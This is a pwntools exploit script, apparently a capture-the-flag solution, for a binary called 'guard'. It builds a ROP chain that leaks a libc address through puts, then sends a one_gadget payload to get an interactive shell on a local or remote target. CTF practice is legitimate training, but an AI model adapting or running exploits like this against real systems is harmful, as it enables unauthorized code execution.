from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./guard"
exe = ELF(_path)
libc = ELF("./libc.so.6")

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

_pop_rdi = 0x401256
_puts = 0x4013CF
_read_gots = 0x404028

def main():
    payload = flat({0x28: p(0x404600) + p(0x404800) + p(_pop_rdi) + p(_read_gots) + p(_puts),
                    0x790: p(0x3fe4d0) * 3,
                    0x7c0: p(0) * int(0x60 / 8),
                    0x820: p(0x404600) * 3,
                    0x848: p(0x404600) * 2})
    chall.sendlineafter(b'chall.', b'1')
    chall.sendlineafter(b'len: ', str(len(payload) + 1).encode())
    chall.recv(timeout = 1)
    chall.sendline(payload)
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x1147d0
    print(hex(libc.address))
    sleep(1)
    chall.sendline(b'1')
    _one_gadget = libc.address + 0xebce2
    _pop_r12_r13 = libc.address + 0x41c48
    payload = flat({0x28: p(0x404600) + p(0x404800) + p(_pop_r12_r13) + p(0) * 2 + p(_one_gadget)})
    chall.sendlineafter(b'len: ', payload)
    check()

if __name__ == "__main__":
    main()
